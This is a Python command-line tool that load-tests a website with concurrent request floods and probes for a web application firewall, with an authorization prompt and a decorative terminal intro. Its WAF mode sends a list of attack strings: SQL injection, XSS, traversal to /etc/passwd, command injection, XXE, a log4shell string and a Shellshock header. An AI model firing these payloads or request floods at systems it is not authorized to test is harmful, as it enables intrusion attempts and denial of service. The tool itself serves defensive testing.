#!/usr/bin/env python3
"""
SiteTest (sitecheck.py) - load test & WAF/firewall detection for YOUR site.

    python3 sitecheck.py                 interactive mode
    python3 sitecheck.py count <url> --count 500 --concurrency 20
    python3 sitecheck.py waf   <url>

See README.md for install instructions (Linux / Windows / macOS).
Only use against a site you own or are explicitly authorized to test.
"""
import argparse
import asyncio
import json
import math
import os
import random
import re
import shutil
import ssl
import statistics
import sys
import time
from dataclasses import dataclass, field
from urllib.parse import urlsplit

try:
    import aiohttp
except ImportError:
    sys.exit(
        "Missing dependency 'aiohttp'.\n"
        "Install it with:  pip install aiohttp   (or: pip3 install aiohttp)\n"
        "See README.md for OS-specific instructions."
    )

try:
    import certifi
    SSL_CONTEXT = ssl.create_default_context(cafile=certifi.where())
except ImportError:
    SSL_CONTEXT = ssl.create_default_context()

try:
    import colorama
    colorama.init()
    HAS_COLOR = True
except ImportError:
    HAS_COLOR = False

BANNER = r"""
===============================================================
  SiteTest - load test & WAF/firewall detection for YOUR site
===============================================================
"""

SAFE_MAX_COUNT = 20000
SAFE_MAX_CONCURRENCY = 300
NICKNAME = "grub dealer"
INTRO_CHARS = "SITETEST"


# ---------------------------------------------------------------- INTRO ----
LILY_ANGLES = [math.radians(a) for a in (15, 75, 135, 195, 255, 315)]


def _ang_dist(a, b):
    return abs(((a - b) + math.pi) % (2 * math.pi) - math.pi)


def _lily_radius_fraction(dx, dy, max_r):
    radius = math.hypot(dx, dy)
    theta = math.atan2(dy, dx)
    curl = 0.35 * (min(radius, max_r) / max_r) ** 1.6
    theta_c = theta - curl
    d = min(_ang_dist(theta_c, a) for a in LILY_ANGLES)
    petal_r = max_r * 0.80 * math.exp(-((d / 0.19) ** 2))
    petal_r = max(petal_r, max_r * 0.05)
    stamen_r = max_r * 1.0 * math.exp(-((d / 0.035) ** 2))
    total_r = max(petal_r, stamen_r)
    return radius / total_r if total_r > 0 else 999.0


def _build_lily_field(width, height):
    cx = (width - 1) / 2
    cy = (height - 1) / 2
    max_r = width / 2 - 1
    field = [[0.0] * width for _ in range(height)]
    for r in range(height):
        for c in range(width):
            dx = c - cx
            dy = (r - cy) * 2.0
            field[r][c] = _lily_radius_fraction(dx, dy, max_r)
    return field


def _lily_color(t):
    t = max(0.0, min(1.0, t))
    if t < 0.15:
        local = t / 0.15
        return f"\x1b[38;2;255;{int(110 * (1 - local))};{int(110 * (1 - local))}m"
    local = (t - 0.15) / 0.85
    return f"\x1b[38;2;{int(255 - 150 * local)};0;0m"


def _build_tendrils(width, height, count=14, steps=20):
    cx, cy = width // 2, height // 2
    cells = set()
    for _ in range(count):
        x, y = float(cx), float(cy)
        angle = random.uniform(0, 2 * math.pi)
        for _ in range(steps):
            angle += random.uniform(-0.5, 0.5)
            x += math.cos(angle) * 1.3
            y += math.sin(angle) * 0.6
            ix, iy = int(round(x)), int(round(y))
            if 0 <= iy < height and 0 <= ix < width:
                cells.add((iy, ix))
    return cells


def play_intro():
    if os.environ.get("SITETEST_NO_INTRO"):
        return
    if not sys.stdout.isatty() or not HAS_COLOR:
        return

    cols, _ = shutil.get_terminal_size(fallback=(80, 24))
    width = max(28, min(cols - 8, 64))
    if width % 2:
        width -= 1
    height = max(12, width // 2)

    field = _build_lily_field(width, height)
    tendrils = _build_tendrils(width, height)
    reveal_tick = [[None] * width for _ in range(height)]

    tendril_frames = 32
    growth_frames = 95
    hold_frames = 22
    delay = 0.060

    reset = "\x1b[0m"
    hide_cursor, show_cursor = "\x1b[?25l", "\x1b[?25h"
    block, glow, dim_red = "█", "░", "\x1b[38;2;70;15;15m"

    try:
        sys.stdout.write(hide_cursor)
        total_frames = tendril_frames + growth_frames + hold_frames
        for tick in range(total_frames):
            vein_frac = min(1.0, tick / tendril_frames)
            p = min(1.0, max(0.0, (tick - tendril_frames) / growth_frames))
            lines = []
            for r in range(height):
                row_chars = []
                for c in range(width):
                    t = field[r][c]
                    if t <= p:
                        if reveal_tick[r][c] is None:
                            reveal_tick[r][c] = tick
                        age = tick - reveal_tick[r][c]
                        if age < 2:
                            row_chars.append(f"\x1b[1m\x1b[38;2;255;230;230m{block}{reset}")
                        else:
                            row_chars.append(f"{_lily_color(t)}{block}{reset}")
                    elif t <= p + 0.12:
                        row_chars.append(f"{dim_red}{glow}{reset}")
                    elif (r, c) in tendrils and random.random() < vein_frac:
                        row_chars.append(f"\x1b[1m\x1b[38;2;90;10;15m{block}{reset}")
                    else:
                        row_chars.append(" ")
                lines.append("".join(row_chars))
            sys.stdout.write("\x1b[H\x1b[J")
            sys.stdout.write("\n".join(lines) + "\n")
            sys.stdout.flush()
            time.sleep(delay)

        title = " SiteTest "
        pad = max(0, (width - len(title)) // 2)
        sys.stdout.write(" " * pad + f"\x1b[1m\x1b[38;2;220;20;20m{title}{reset}\n")
        sys.stdout.flush()
        time.sleep(1.0)
        sys.stdout.write("\x1b[H\x1b[J")
    except KeyboardInterrupt:
        sys.stdout.write("\x1b[H\x1b[J")
    finally:
        sys.stdout.write(show_cursor)
        sys.stdout.flush()


# ------------------------------------------------------------ AUTH GATE ----
def confirm_authorization(target: str, yes_flag: bool) -> None:
    host = urlsplit(target).netloc or target
    if yes_flag:
        print(f"[ok] --yes-i-own-this passed: proceeding against {host}")
        return
    print("=" * 63)
    print(" AUTHORIZATION CHECK")
    print("=" * 63)
    print(f" Target: {target}")
    print(" This will send real traffic (potentially a lot of it) to")
    print(" this host. Only continue if you own this site/server, or")
    print(" hold explicit written authorization to load-test it.")
    print("=" * 63)
    try:
        answer = input(f'Type exactly "I OWN {host}" to continue: ').strip()
    except EOFError:
        answer = ""
    if answer != f"I OWN {host}":
        sys.exit("Confirmation not given - aborting, no traffic sent.")


def normalize_url(raw: str) -> str:
    raw = raw.strip()
    if not re.match(r"^[a-zA-Z][a-zA-Z0-9+.\-]*://", raw):
        raw = "https://" + raw
    return raw


def ask_int(prompt: str, default: int) -> int:
    while True:
        raw = input(f"{prompt} [default {default}]: ").strip()
        if raw == "":
            return default
        try:
            v = int(raw)
            if v <= 0:
                print("Please enter a positive integer.")
                continue
            return v
        except ValueError:
            print("Please enter an integer.")


def ask_float(prompt: str, default: float) -> float:
    while True:
        raw = input(f"{prompt} [default {default}]: ").strip()
        if raw == "":
            return default
        try:
            return float(raw)
        except ValueError:
            print("Please enter a number.")


def ask_yes_no(prompt: str, default_no=True) -> bool:
    suffix = "[y/n, default: n]" if default_no else "[y/n, default: y]"
    raw = input(f"{prompt} {suffix}: ").strip().lower()
    if raw == "":
        return not default_no
    return raw in ("y", "yes")


# -------------------------------------------------------------- RESULTS ----
@dataclass
class ReqResult:
    ok: bool
    status: int
    latency_ms: float
    error: str = ""
    label: str = ""


@dataclass
class Stats:
    results: list = field(default_factory=list)

    def add(self, r: ReqResult):
        self.results.append(r)

    def summary(self):
        n = len(self.results)
        if n == 0:
            return {"count": 0}
        latencies = sorted(r.latency_ms for r in self.results if r.ok)
        errors = [r for r in self.results if not r.ok]
        status_counts = {}
        for r in self.results:
            status_counts[r.status] = status_counts.get(r.status, 0) + 1

        def pct(p):
            if not latencies:
                return None
            k = max(0, min(len(latencies) - 1, math.ceil(p / 100 * len(latencies)) - 1))
            return round(latencies[k], 2)

        return {
            "count": n,
            "ok": n - len(errors),
            "errors": len(errors),
            "error_rate_pct": round(100 * len(errors) / n, 2),
            "status_counts": status_counts,
            "latency_ms": {
                "min": round(min(latencies), 2) if latencies else None,
                "p50": pct(50),
                "p90": pct(90),
                "p95": pct(95),
                "p99": pct(99),
                "max": round(max(latencies), 2) if latencies else None,
                "mean": round(statistics.mean(latencies), 2) if latencies else None,
            },
        }


# -------------------------------------------------------------- COLORS ----
_URL_COLOR = "\x1b[38;2;90;160;255m"
_GREEN = "\x1b[38;2;70;220;110m"
_CYAN = "\x1b[38;2;80;200;230m"
_YELLOW = "\x1b[38;2;255;210;60m"
_RED = "\x1b[38;2;255;80;80m"


def _colorize(text, code):
    if not HAS_COLOR or not code:
        return text
    return f"{code}{text}\x1b[0m"


def status_color_code(status):
    if status == 0:
        return _RED
    if 200 <= status < 300:
        return _GREEN
    if 300 <= status < 400:
        return _CYAN
    if 400 <= status < 500:
        return _YELLOW
    if 500 <= status < 600:
        return _RED
    return ""


def color_url(url):
    return _colorize(url, _URL_COLOR)


def color_status_tag(tag, status):
    return _colorize(tag, status_color_code(status))


def fmt_status(r):
    text = str(r.status) if r.status else ("ERR:" + r.error)
    return color_status_tag(text, r.status)


async def do_request(session, method, url, timeout):
    start = time.monotonic()
    try:
        async with session.request(method, url, timeout=timeout) as resp:
            await resp.read()
            latency_ms = (time.monotonic() - start) * 1000
            return ReqResult(ok=resp.status < 500, status=resp.status, latency_ms=latency_ms)
    except asyncio.TimeoutError:
        return ReqResult(ok=False, status=0, latency_ms=(time.monotonic() - start) * 1000, error="timeout")
    except Exception as e:
        return ReqResult(ok=False, status=0, latency_ms=(time.monotonic() - start) * 1000, error=str(e))


# ------------------------------------------------------------ LOAD TEST ----
async def run_load_test_count(url, total, concurrency, delay_ms, timeout_s, method="GET"):
    sem = asyncio.Semaphore(concurrency)
    stats = Stats()
    timeout = aiohttp.ClientTimeout(total=timeout_s)
    connector = aiohttp.TCPConnector(limit=concurrency + 5, ssl=SSL_CONTEXT)
    done = 0
    width = len(str(total))

    async with aiohttp.ClientSession(connector=connector) as session:
        async def worker(i):
            nonlocal done
            async with sem:
                if delay_ms:
                    await asyncio.sleep(delay_ms / 1000)
                r = await do_request(session, method, url, timeout)
                stats.add(r)
                done += 1
                tag = f"{r.status} {'OK' if r.ok else 'ERROR'}" if r.status else f"ERROR: {r.error}"
                tag_padded = f"{tag:<16}"
                print(f"[{done:>{width}}/{total}] {method} {color_url(url)} -> {color_status_tag(tag_padded, r.status)} ({r.latency_ms:.0f} ms)")

        tasks = [asyncio.create_task(worker(i)) for i in range(total)]
        try:
            await asyncio.gather(*tasks)
        except KeyboardInterrupt:
            for t in tasks:
                t.cancel()
            raise
    return stats


def print_load_summary(summary):
    print("\n" + "=" * 63)
    print(" SUMMARY")
    print("=" * 63)
    print(json.dumps(summary, indent=2, ensure_ascii=False))
    print("-" * 63)
    if summary.get("count", 0) == 0:
        print("No requests completed - check the URL / network / timeout.")
        return
    err = summary["error_rate_pct"]
    if err < 1:
        print(f"RESULT: the site handled the load well (error rate {err}%).")
    elif err < 10:
        print(f"RESULT: minor degradation under load (error rate {err}%). "
              "Check the p95/p99 latency above for slowdowns.")
    else:
        print(f"RESULT: the site struggled under this load (error rate {err}%). "
              "Consider scaling resources, caching/CDN, or edge rate-limiting.")
    print("=" * 63)


# ------------------------------------------------------------- WAF MODE ----
WAF_PAYLOADS = [
    ("sqli_classic", "' OR '1'='1"),
    ("sqli_union", "1 UNION SELECT NULL,NULL,NULL--"),
    ("sqli_comment", "1; DROP TABLE users--"),
    ("xss_script", "<script>alert(1)</script>"),
    ("xss_img", "<img src=x onerror=alert(1)>"),
    ("path_traversal", "../../../../etc/passwd"),
    ("path_traversal_win", "..\\..\\..\\windows\\win.ini"),
    ("cmd_injection", ";cat /etc/passwd;"),
    ("cmd_injection2", "|whoami"),
    ("lfi_php_wrapper", "php://filter/convert.base64-encode/resource=index.php"),
    ("nosql_injection", '{"$ne": null}'),
    ("xxe_probe", "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">"),
    ("log4shell_probe", "${jndi:ldap://example.invalid/a}"),
    ("ssti_probe", "{{7*7}}"),
    ("null_byte", "test%00.jpg"),
    ("long_string", "A" * 8000),
]

SUSPICIOUS_HEADERS = [
    ("User-Agent", "() { :; }; echo VULNERABLE"),
    ("X-Forwarded-For", "' OR '1'='1"),
    ("Referer", "<script>alert(1)</script>"),
]


async def waf_probe(url, timeout_s, delay_s):
    timeout = aiohttp.ClientTimeout(total=timeout_s)
    results = []
    connector = aiohttp.TCPConnector(ssl=SSL_CONTEXT)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        base = await do_request(session, "GET", url, timeout)
        results.append(("baseline_clean_request", base))
        print(f"  baseline               -> {fmt_status(base)}")
        await asyncio.sleep(delay_s)

        sep = "&" if "?" in url else "?"
        for name, payload in WAF_PAYLOADS:
            test_url = f"{url}{sep}q={payload}"
            r = await do_request(session, "GET", test_url, timeout)
            r.label = name
            results.append((name, r))
            print(f"  {name:<22} -> {fmt_status(r)}")
            await asyncio.sleep(delay_s)

        for header_name, header_val in SUSPICIOUS_HEADERS:
            start = time.monotonic()
            try:
                async with session.get(url, headers={header_name: header_val}, timeout=timeout) as resp:
                    await resp.read()
                    r = ReqResult(ok=resp.status < 500, status=resp.status,
                                  latency_ms=(time.monotonic() - start) * 1000,
                                  label=f"header_{header_name}")
            except Exception as e:
                r = ReqResult(ok=False, status=0, latency_ms=(time.monotonic() - start) * 1000,
                              error=str(e), label=f"header_{header_name}")
            results.append((f"header_{header_name}", r))
            print(f"  header_{header_name:<15} -> {fmt_status(r)}")
            await asyncio.sleep(delay_s)

        burst_results = await asyncio.gather(
            *[do_request(session, "GET", url, timeout) for _ in range(20)]
        )
        results.append(("burst_20_concurrent", burst_results))

    return results


def report_waf_results(results, baseline_status):
    print("\n" + "=" * 63)
    print(" WAF / FIREWALL DETECTION REPORT")
    print("=" * 63)
    blocked_codes = {403, 406, 429, 451, 503}
    print(f" Baseline (clean) request status: {baseline_status}\n")
    print(f" {'Test':<28} {'Status':<8} {'Verdict'}")
    print(" " + "-" * 55)
    blocked_count = 0
    total = 0
    for name, r in results:
        if name == "burst_20_concurrent":
            continue
        total += 1
        if r.status == 0:
            verdict = f"NO RESPONSE ({r.error}) - possibly blocked at network/WAF layer"
            blocked_count += 1
        elif r.status in blocked_codes and r.status != baseline_status:
            verdict = "BLOCKED by WAF/firewall"
            blocked_count += 1
        elif r.status == baseline_status:
            verdict = "passed through (same as baseline)"
        else:
            verdict = f"different response (status {r.status}) - investigate"
        status_padded = f"{r.status!s:<8}"
        print(f" {name:<28} {color_status_tag(status_padded, r.status)} {verdict}")

    for name, burst in results:
        if name == "burst_20_concurrent":
            codes = {}
            for r in burst:
                codes[r.status] = codes.get(r.status, 0) + 1
            print(f"\n Burst of 20 concurrent requests - status distribution: {codes}")
            if 429 in codes or 503 in codes:
                print("   -> rate limiting appears active.")
            else:
                print("   -> no rate-limiting observed on this small burst.")

    print("\n" + "-" * 63)
    if blocked_count == 0:
        print(" RESULT: None of the signature payloads were blocked.")
        print("         WAF/firewall does NOT appear to filter these common")
        print("         attack patterns (or there's no WAF on this endpoint).")
    elif blocked_count == total:
        print(" RESULT: All signature payloads were blocked. WAF appears")
        print("         active and effective against these common patterns.")
    else:
        print(f" RESULT: {blocked_count}/{total} signature payloads were blocked.")
        print("         WAF is active but may not cover every pattern tested.")
    print("=" * 63)


# -------------------------------------------------------------- BRANDING ----
def _supports_unicode():
    try:
        "✿".encode(sys.stdout.encoding or "utf-8")
        return True
    except Exception:
        return False


FLOWER = "✿" if _supports_unicode() else "*"


def _color(code):
    return code if HAS_COLOR else ""


def _c_reset():
    return "\x1b[0m" if HAS_COLOR else ""


def _term_width(default=60):
    cols, _ = shutil.get_terminal_size(fallback=(default, 24))
    return min(cols, default)


def print_nickname_header():
    width = _term_width()
    pad = max(0, (width - len(NICKNAME)) // 2)
    print()
    print(" " * pad + _color("\x1b[1m\x1b[38;2;255;170;0m") + NICKNAME + _c_reset())
    print()


def _flower_line(width):
    unit = f" {FLOWER} "
    return (unit * (width // len(unit) + 1))[:width]


def print_menu_top():
    width = _term_width()
    print(_color("\x1b[38;2;255;120;60m") + _flower_line(width) + _c_reset())
    title = "SiteTest"
    pad = max(0, (width - len(title)) // 2)
    print(" " * pad + _color("\x1b[1m") + title + _c_reset())
    print(_color("\x1b[38;2;255;120;60m") + _flower_line(width) + _c_reset())
    print()


def print_menu_bottom():
    width = _term_width()
    print()
    print(_color("\x1b[38;2;255;120;60m") + _flower_line(width) + _c_reset())
    pad = max(0, (width - len(NICKNAME)) // 2)
    print(" " * pad + _color("\x1b[38;2;255;170;0m") + NICKNAME + _c_reset())
    print(_color("\x1b[38;2;255;120;60m") + _flower_line(width) + _c_reset())
    print()


# ------------------------------------------------------------ INTERACTIVE ----
def interactive_main():
    print_nickname_header()
    play_intro()
    print(BANNER)

    print_menu_top()
    raw_url = input("Enter the URL of the site to test (e.g. example.com): ").strip()
    if not raw_url:
        sys.exit("No URL given - exiting.")
    url = normalize_url(raw_url)
    print(f"-> target: {url}\n")

    confirm_authorization(url, yes_flag=False)

    total = ask_int("How many requests should be sent", 100)
    concurrency = ask_int("How many requests in parallel (concurrency)", 10)

    if total > 5000 or concurrency > 200:
        print("\n[!] This is a fairly heavy load.")
        if not ask_yes_no(f"Really send {total} requests with concurrency={concurrency}?", default_no=True):
            sys.exit("Cancelled by user.")

    delay_ms = ask_float("Delay between requests in milliseconds", 0)
    timeout_s = ask_float("Timeout for a single request in seconds", 10)
    print_menu_bottom()

    print(f"\n[+] Sending {total} requests to {url} (concurrency={concurrency})...\n")
    try:
        stats = asyncio.run(run_load_test_count(url, total, concurrency, delay_ms, timeout_s))
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user (Ctrl+C).")
        return

    print_load_summary(stats.summary())

    if ask_yes_no("\nAlso run a WAF/firewall detection probe (safe signature requests)?", default_no=True):
        print(f"\n[+] Running WAF probe against {url} ...\n")
        results = asyncio.run(waf_probe(url, timeout_s, 0.3))
        report_waf_results(results, results[0][1].status)


# ----------------------------------------------------------- CLI (scripts) --
def build_parser():
    p = argparse.ArgumentParser(prog="sitecheck.py", description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = p.add_subparsers(dest="mode", required=True)

    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("url", help="Target URL, e.g. https://example.com/")
    common.add_argument("--timeout", type=float, default=10.0, help="Per-request timeout in seconds (default 10)")
    common.add_argument("--yes-i-own-this", action="store_true",
                         help="Skip the interactive authorization prompt (use in scripts/CI you control)")
    common.add_argument("--json", metavar="FILE", help="Write JSON results to FILE")
    common.add_argument("--force", action="store_true", help="Allow exceeding built-in safety ceilings")

    count_p = sub.add_parser("count", parents=[common], help="Send an exact number of requests, non-interactively")
    count_p.add_argument("--count", type=int, default=100, help="Total number of requests to send (default 100)")
    count_p.add_argument("--concurrency", type=int, default=10, help="Max concurrent requests (default 10)")
    count_p.add_argument("--delay-ms", type=float, default=0.0, help="Delay between requests in ms (default 0)")
    count_p.add_argument("--method", default="GET", help="HTTP method (default GET)")

    waf_p = sub.add_parser("waf", parents=[common], help="WAF/firewall detection probe")
    waf_p.add_argument("--delay", type=float, default=0.3, help="Delay between probe requests in seconds (default 0.3)")

    return p


def main():
    if len(sys.argv) == 1:
        interactive_main()
        return

    args = build_parser().parse_args()

    if args.mode == "count" and not args.force:
        if args.count > SAFE_MAX_COUNT:
            sys.exit(f"--count {args.count} exceeds safety ceiling {SAFE_MAX_COUNT}. Pass --force to override.")
        if args.concurrency > SAFE_MAX_CONCURRENCY:
            sys.exit(f"--concurrency {args.concurrency} exceeds safety ceiling {SAFE_MAX_CONCURRENCY}. Pass --force to override.")

    confirm_authorization(args.url, args.yes_i_own_this)

    if args.mode == "count":
        print(f"[+] Sending {args.count} requests to {args.url} (concurrency={args.concurrency})...\n")
        stats = asyncio.run(run_load_test_count(args.url, args.count, args.concurrency, args.delay_ms, args.timeout, args.method))
        summary = stats.summary()
        print_load_summary(summary)
        if args.json:
            with open(args.json, "w") as f:
                json.dump(summary, f, indent=2)
            print(f"\n[+] Summary written to {args.json}")

    elif args.mode == "waf":
        results = asyncio.run(waf_probe(args.url, args.timeout, args.delay))
        baseline_status = results[0][1].status
        report_waf_results(results, baseline_status)
        if args.json:
            serializable = []
            for name, r in results:
                if name == "burst_20_concurrent":
                    serializable.append({"test": name, "statuses": [x.status for x in r]})
                else:
                    serializable.append({"test": name, "status": r.status, "latency_ms": r.latency_ms, "error": r.error})
            with open(args.json, "w") as f:
                json.dump(serializable, f, indent=2)
            print(f"\n[+] Results written to {args.json}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit("\nAborted by user.")
